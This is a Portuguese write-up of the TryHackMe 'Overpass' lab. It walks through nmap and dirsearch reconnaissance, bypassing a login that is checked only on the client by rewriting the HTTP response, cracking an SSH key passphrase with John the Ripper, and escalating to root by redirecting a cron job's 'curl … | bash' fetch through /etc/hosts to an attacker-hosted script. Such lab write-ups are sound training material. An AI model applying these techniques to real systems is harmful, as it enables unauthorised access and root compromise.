# Overpass — TryHackMe

- **Plataforma:** TryHackMe
- **Objetivo:** Obter acesso inicial, escalar privilégios até `root` e capturar as flags.
- **Data:** 05/11/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 10.66.164.152
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-05 12:41 -0500
Nmap scan report for 10.66.164.152
Host is up (0.15s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## 2. Enumeração Web

O site principal não tinha informações relevantes. Rodei então o `dirsearch`:

```bash
dirsearch -e php,asp,aspx,pl,js,html,xml,txt,pdf,jpg,png -u http://10.66.164.152:80/ -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt -t 100 2>&1
```

Diretórios encontrados:

```text
301 - /img       -> img/
301 - /downloads -> downloads/
301 - /aboutus   -> aboutus/
301 - /admin     -> /admin/
301 - /css       -> css/
```

## 3. Exploração (Bypass de Autenticação no Client-Side)

A rota `/admin/` exibia um formulário de login. Analisando o JavaScript no lado do cliente:

> _[Nota: captura de tela original do Notion removida neste export.]_

```javascript
if (statusOrCookie === "Incorrect credentials") {
    loginStatus.textContent = "Incorrect Credentials"
    passwordBox.value = ""
} else {
    Cookies.set("SessionToken", statusOrCookie)
    window.location = "/admin"
}
```

Toda a lógica de validação ocorria no *client-side*: se a resposta não fosse exatamente `"Incorrect credentials"`, o navegador definia o cookie `SessionToken` e redirecionava para `/admin`.

Interceptando a resposta HTTP com o Burp Suite, substituí o texto `"Incorrect credentials"` por um valor qualquer para definir um cookie `SessionToken` e contornar o login.

Na área administrativa, encontrei uma chave privada SSH criptografada do usuário `james`:

```text
-----BEGIN RSA PRIVATE KEY-----
<PRIVATE_KEY_REDACTED>
-----END RSA PRIVATE KEY-----
```

## 4. Quebra da Senha da Chave e Acesso SSH

Salvei a chave em `id_rsa`, converti para um hash compatível com o John the Ripper e quebrei a senha:

```bash
ssh2john id_rsa > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Senha encontrada: `james13`.

Acessei o servidor via SSH como `james` e capturei a flag de usuário:

- **Flag de usuário:** `<FLAG_REDACTED>`

## 5. Escalação de Privilégios

Analisando `/etc/crontab`, encontrei uma tarefa agendada fora do padrão executada como `root` a cada minuto:

```text
# Update builds from latest code
* * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash
```

Como o arquivo `/etc/hosts` permitia alteração (sequestro de resolução local do domínio `overpass.thm`), apontei `overpass.thm` para o meu IP e hospedei um script malicioso em `/downloads/src/buildscript.sh`.

Após aguardar um minuto, o cron baixou e executou o script como `root`, concedendo privilégios máximos.

- **Flag de root:** `<FLAG_REDACTED>`
